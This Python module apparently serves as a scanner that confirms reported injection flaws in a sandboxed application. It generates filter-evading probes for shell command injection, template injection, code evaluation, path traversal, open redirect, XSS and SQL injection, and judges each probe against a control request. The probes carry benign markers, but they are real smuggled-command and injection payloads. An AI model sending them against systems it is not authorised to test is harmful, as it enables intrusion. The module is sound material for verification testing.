"""Several forms of one attack for each class, each with its control, for an application that runs in our own sandbox.

A patch is no fix when it stops the one payload that was reported. So the forms of a class have no sign or word in common that a
filter could take out while the input still reaches the call: not `$`, not `*`, not `<`, not a blank. A form holds when the answer shows a computed value, a planted file, or an answer that follows a condition, and the
control beside it does not. Nothing here reads, changes or stops anything: the values print, compare and point.
"""
from __future__ import annotations

import html
import json
import re
import secrets
from collections.abc import Awaitable, Callable
from dataclasses import dataclass, field, replace
from html.parser import HTMLParser
from urllib.parse import parse_qsl, quote, quote_plus, urlencode, urljoin, urlsplit

NOWHERE = "elsewhere.invalid"


@dataclass(frozen=True)
class Request:
    """The request of the finding, and which of its inputs is the one."""
    method: str
    path: str                                   # with its query
    where: str = "query"                        # query | body | path | header | cookie | any
    name: str = ""
    value: str = "1"
    body: str = ""
    headers: dict[str, str] = field(default_factory=dict)

    def with_value(self, value: str) -> Request:
        if self.where == "header":
            return replace(self, headers={**self.headers, self.name: value})
        if self.where == "cookie":
            return replace(self, headers={**self.headers, "Cookie": f"{self.name}={quote(value, safe='')}"})
        path, _, query = self.path.partition("?")
        if self.where == "path":
            return replace(self, path=path.replace("{" + self.name + "}", quote(value, safe="")) + (f"?{query}" if query else ""))
        if self.where == "body" or self.where == "any" and self.method != "GET":
            return replace(self, **self._body(value))
        pairs = [(n, v) for n, v in parse_qsl(query, keep_blank_values=True) if n != self.name]
        return replace(self, path=f"{path}?{urlencode([*pairs, (self.name, value)])}")

    def _body(self, value: str) -> dict:
        try:
            fields = json.loads(self.body) if self.body.lstrip().startswith("{") else None
        except ValueError:
            fields = None
        if isinstance(fields, dict):
            return {"body": json.dumps({**fields, self.name: value}), "headers": {**self.headers, "Content-Type": "application/json"}}
        pairs = [(n, v) for n, v in parse_qsl(self.body, keep_blank_values=True) if n != self.name]
        return {"body": urlencode([*pairs, (self.name, value)]), "headers": {**self.headers, "Content-Type": "application/x-www-form-urlencoded"}}


@dataclass(frozen=True)
class Answer:
    status: int                                 # 0: none came
    headers: dict[str, str] = field(default_factory=dict)
    body: str = ""


Send = Callable[[Request], Awaitable[Answer]]


def _letters(first: str) -> str:
    """A word without a digit, so that a filter of digits does not hide what the application does with it."""
    return first + "".join(secrets.choice("bcdfghjklmnpqrstvwxyz") for _ in range(11))


@dataclass(frozen=True)
class Marks:
    """What the sandbox and the forms share for one try: numbers, a word in two halves, and the file planted beside the application."""
    a: int = field(default_factory=lambda: 1000 + secrets.randbelow(9000))
    b: int = field(default_factory=lambda: 1000 + secrets.randbelow(9000))
    x: int = field(default_factory=lambda: 10 ** 11 + secrets.randbelow(10 ** 11))
    y: int = field(default_factory=lambda: 10 ** 11 + secrets.randbelow(10 ** 11))
    left: str = field(default_factory=lambda: _letters("m"))
    right: str = field(default_factory=lambda: _letters("w"))
    file: str = ""                              # its full path in the sandbox
    content: str = field(default_factory=lambda: "planted-" + secrets.token_hex(12))

    @property
    def product(self) -> str:
        return str(self.a * self.b)

    @property
    def sum(self) -> str:
        return str(self.x + self.y)

    @property
    def word(self) -> str:
        return self.left + self.right


@dataclass
class Held:
    form: str
    holds: bool
    status: int


# name -> (what is sent, what shows that it worked: a value that is not in it)
Forms = dict[str, tuple[str, str]]


def _shell(value: str, m: Marks, base: str) -> Forms:
    add, times, join = f"expr {m.x} + {m.y}", f"echo $(({m.a}*{m.b}))", f"printf %s%s {m.left} {m.right}"
    return {"a second command": (f"{value};{add}", m.sum), "a pipe": (f"{value}|{join}", m.word), "in the background": (f"{value}&{add}", m.sum), "and": (f"{value}&&{join}", m.word),
            "or": (f"{value}||{add}", m.sum), "a new line": (f"{value}\n{join}\n", m.word), "in brackets": (f"{value}$({times})", m.product), "in backquotes": (f"{value}`{add}`", m.sum),
            "without blanks": (f"{value};expr\t{m.x}\t+\t{m.y}", m.sum), "a count": (f"{value};{times}", m.product),
            "out of double quotes": (f'{value}";{add};"', m.sum), "out of quotes": (f"{value}';{join};'", m.word), "a pipe out of quotes": (f"{value}'|{add}|cat '", m.sum)}


def _template(value: str, m: Marks, base: str) -> Forms:
    less, text = f"{m.x}-(-{m.y})", f'"{m.left}"+"{m.right}"'
    return {"double braces": (f"{{{{{m.a}*{m.b}}}}}", m.product), "a method": (f"{{{{({m.x}).__add__({m.y})}}}}", m.sum), "minus": (f"{{{{{less}}}}}", m.sum),
            "a list": (f"{{{{[{m.x},{m.y}]|sum}}}}", m.sum), "two texts": (f"{{{{'{m.left}'~'{m.right}'}}}}", m.word), "a statement": (f"{{% print({m.x}+{m.y}) %}}", m.sum),
            "dollar braces": (f"${{{m.a}*{m.b}}}", m.product), "dollar braces, minus": (f"${{{less}}}", m.sum), "dollar braces, two texts": (f"${{{text}}}", m.word),
            "percent signs": (f"<%= {m.a}*{m.b} %>", m.product), "percent signs, minus": (f"<%= {less} %>", m.sum), "percent signs, two texts": (f"<%= {text} %>", m.word),
            "a hash": (f"#{{{m.a}*{m.b}}}", m.product), "a hash, minus": (f"#{{{less}}}", m.sum)}


def _code(value: str, m: Marks, base: str) -> Forms:
    return {"a product": (f"{m.a}*{m.b}", m.product), "a sum": (f"{m.x}+{m.y}", m.sum), "minus": (f"{m.x}-(-{m.y})", m.sum), "a method": (f"({m.x}).__add__({m.y})", m.sum),
            "a list": (f"sum([{m.x},{m.y}])", m.sum), "two texts": (f"'{m.left}'+'{m.right}'", m.word), "a script's call": (f"Number({m.x})+Number({m.y})", m.sum),
            "two texts side by side": (f'"{m.left}" "{m.right}"', m.word), "two texts with a point": (f"'{m.left}'.'{m.right}'", m.word),
            "out of quotes": (f"'+str({m.x}+{m.y})+'", m.sum)}


def _path(value: str, m: Marks, base: str) -> Forms:
    up, file = "../" * 12, m.file.lstrip("/")
    sent = {"up and down": up + file, "the full path": m.file, "doubled": "....//" * 12 + file, "encoded twice": quote(up + file, safe=""), "from here": "./" + up + file,
            "turned about": "..\\/" * 12 + file, "slashes twice": "..//" * 12 + file}
    if (folder := value.rpartition("/")[0]):
        sent["from a known folder"] = f"{folder}/{up}{file}"
    return {name: (text, m.content) for name, text in sent.items()}


def _elsewhere(value: str, m: Marks, base: str) -> Forms:
    here = urlsplit(base).hostname or "localhost"
    sent = {"an address": f"https://{NOWHERE}/", "without a scheme": f"//{NOWHERE}/", "a backslash": f"/\\{NOWHERE}/", "two backslashes": f"\\\\{NOWHERE}/", "a slash too many": f"///{NOWHERE}/",
            "a tab inside": f"/\t/{NOWHERE}/", "a new line inside": f"/\n/{NOWHERE}/", "a tab in the scheme": f"ht\ttps://{NOWHERE}/", "a blank in front": f" https://{NOWHERE}/",
            "one slash": f"https:/{NOWHERE}/", "in capitals": f"HTTPS://{NOWHERE}/", "a login in front": f"https://{here}@{NOWHERE}/", "a name that begins alike": f"https://{here}.{NOWHERE}/",
            "with a known path": f"//{NOWHERE}{value if value.startswith('/') else '/'}"}
    return {name: (text, NOWHERE) for name, text in sent.items()}


def _markup(value: str, m: Marks, base: str) -> Forms:
    w = m.word
    sent = {"an image": f"<img src=x onerror={w}>", "a drawing": f"<svg/onload={w}>", "a script": f"<script>{w}</script>", "a detail": f"<details open ontoggle={w}>", "in capitals": f"<ScRiPt>{w}</sCrIpT>",
            "out of a closed place": f"--></textarea></title></style></script><svg onload={w}>", "out of double quotes": f'{value}" autofocus onfocus={w} x="', "out of quotes": f"{value}' autofocus onfocus={w} x='",
            "beside a value": f"{value} autofocus onfocus={w} x=", "a link": f"javascript:{w}//", "out of a text in double quotes": f'{value}";{w};//', "out of a text in quotes": f"{value}';{w};//",
            "out of a text, minus": f"{value}'-{w}-'", "out of a double text, minus": f'{value}"-{w}-"', "a backslash in front": f'{value}\\";{w};//', "a value of a script": f"1;{w}", "in a text of backquotes": f"${{{w}}}"}
    return {name: (text, w) for name, text in sent.items()}


_VALUES: dict[str, Callable[[str, Marks, str], Forms]] = {
    "command_injection": _shell, "ssti": _template, "code_eval": _code, "path_traversal": _path, "open_redirect": _elsewhere, "xss": _markup}
# What stands after the value, with two places for signs: the same sign makes a true condition, 9 in the second a false one.
_CONDITIONS = {
    "in quotes": "' AND '{0}'='{1}", "in quotes, or": "zz' OR '{0}'='{1}", "in quotes, without blanks": "'/**/aNd/**/'{0}'/**/lIkE/**/'{1}", "in quotes, to the end of the line": "' OR {0}={1} -- ",
    "in quotes, without words": "zz'=({0}={1})-'1", "in double quotes, without words": 'zz"=({0}={1})-"1',
    "a number": " AND {0}={1}", "a number, or": " AND 1=2 OR {0} LIKE {1}", "a number in brackets": "/**/AND/**/({0})>=({1})", "a number, a product": "*({0}={1})", "a number, like": "*({0} LIKE {1})",
    "in double quotes": '" AND "{0}"="{1}', "in double quotes, or": 'zz" OR "{0}" LIKE "{1}', "in double quotes, without blanks": '"/**/aNd/**/"{0}"/**/lIkE/**/"{1}'}
KINDS = frozenset({*_VALUES, "sqli"})


def _leads_to(address: str, base: str) -> str:
    """The host a browser goes to: it drops tabs and new lines, turns backslashes and does not count the slashes of http."""
    text = re.sub(r"[\t\r\n]", "", address).strip("".join(map(chr, range(33)))).replace("\\", "/")
    found = re.match(r"(?i)(https?:)?/{2,}|(https?:)/", text)
    if found is not None:
        text = f"{(found[1] or found[2] or 'http:').lower()}//{text[found.end():]}"
    try:
        return (urlsplit(urljoin(base, text)).hostname or "").lower()
    except ValueError:
        return ""


def _outside_of_texts(code: str) -> str:
    """The code of a script without its texts and comments; what `${...}` in backquotes holds is code."""
    out, at, inside = [], 0, [""]
    while at < len(code):
        sign, quoted = code[at], inside[-1]
        if quoted in ("'", '"', "`"):
            if sign == "\\":
                at += 2
                continue
            if quoted == "`" and code.startswith("${", at):
                inside.append("}")
                at += 1
            elif sign == quoted or sign == "\n" and quoted != "`":
                inside.pop()
        elif code.startswith("//", at) or code.startswith("/*", at):
            end = code.find("\n" if code[at + 1] == "/" else "*/", at + 2)
            at = len(code) if end < 0 else end + 1
            continue
        elif sign in "'\"`":
            inside.append(sign)
        elif sign == "}" and quoted == "}":
            inside.pop()
        else:
            out.append(sign)
        at += 1
    return "".join(out)


class _Page(HTMLParser):
    """Whether a word became code: the value of an `on...` attribute, a javascript: address, or code of a script outside of its texts."""

    def __init__(self, word: str) -> None:
        super().__init__(convert_charrefs=True)
        self.word, self.runs, self.script = word, False, False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        given = {name: value or "" for name, value in reversed(attrs)}      # of two of one name the first counts
        self.script = tag == "script" and given.get("type", "").strip().lower() in ("", "module", "text/javascript", "application/javascript")
        for name, value in given.items():
            if self.word not in value:
                continue
            address = re.sub(r"[\x00-\x20]", "", value).lower()
            if name.startswith("on") and self.word in _outside_of_texts(value) or name in ("href", "src", "action", "formaction") and address.startswith("javascript:"):
                self.runs = True

    def handle_endtag(self, tag: str) -> None:
        self.script = self.script and tag != "script"

    def handle_data(self, data: str) -> None:
        self.runs = self.runs or self.script and self.word in _outside_of_texts(data)


def _runs(body: str, word: str) -> bool:
    page = _Page(word)
    page.feed(body)
    page.close()
    return page.runs


def _proved(kind: str, expected: str, answer: Answer, base: str) -> bool:
    if kind == "open_redirect":
        to = _leads_to(next((v for n, v in answer.headers.items() if n.lower() == "location"), ""), base)
        return 300 <= answer.status < 400 and (to == NOWHERE or to.endswith("." + NOWHERE))
    if kind == "xss":
        kind_of = next((v for n, v in answer.headers.items() if n.lower() == "content-type"), "").lower()
        return "html" in kind_of and _runs(answer.body, expected)
    return expected in answer.body


def _without(body: str, value: str) -> str:
    """The answer without the value it repeats, in the ways a page or a header writes it."""
    for way in (value, html.escape(value), html.escape(value, quote=False), quote(value), quote(value, safe=""), quote_plus(value), json.dumps(value)[1:-1]):
        body = body.replace(way, "")
    return body


async def _follows(send: Send, asked: Request, start: str, condition: str) -> tuple[bool, int]:
    """Whether the answer follows the condition: two true ones of other signs give one answer, two false ones another."""
    values = [start + condition.format(*signs) for signs in (("7", "7"), ("7", "9"), ("5", "5"), ("5", "9"))]
    said = [await send(asked.with_value(v)) for v in values]
    shown = [(a.status, _without(a.body, v)) for a, v in zip(said, values)]
    return shown[0] == shown[2] and shown[1] == shown[3] and shown[0] != shown[1] and all(a.status for a in said), max(a.status if a.status else 599 for a in said)


async def attack(kind: str, asked: Request, send: Send, marks: Marks, base: str) -> list[Held]:
    """Every form of the class, sent once; a form counts only when the plain value does not show the same."""
    out = []
    if kind == "sqli":
        for form, condition in _CONDITIONS.items():
            holds, status = await _follows(send, asked, "" if condition.startswith("zz") else asked.value, condition)
            out.append(Held(form, holds, status))
        return out
    control = await send(asked.with_value(asked.value))
    for form, (value, expected) in _VALUES[kind](asked.value, marks, base).items():
        if asked.where == "header" and re.search(r"[\r\n]", value):
            continue            # no header can carry it
        answer = await send(asked.with_value(value))
        out.append(Held(form, _proved(kind, expected, answer, base) and not _proved(kind, expected, control, base), answer.status))
    return out


__all__ = ["Answer", "Held", "KINDS", "Marks", "Request", "Send", "attack"]
